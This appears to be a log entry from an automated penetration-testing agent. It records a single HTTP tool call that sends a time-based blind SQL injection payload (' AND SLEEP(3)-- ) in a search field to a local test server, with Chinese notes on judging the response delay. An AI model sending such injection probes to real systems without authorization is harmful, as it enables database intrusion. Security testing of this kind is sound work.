# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, 响应延迟\u003e3s则时间盲注成立, 否则注入证伪并收口","directly_call_identifier":"search_sqli_sleep_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"search=article' AND SLEEP(3)-- ","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:8081/sku_search.php"},"identifier":"search_sqli_sleep_probe","next_movements":[{"content":"对 sku_search.php 发送 SLEEP(3) 时间型探测并测量响应延迟","id":"search_sqli_diff_1_2_1","op":"doing"}],"server_name":""}
```

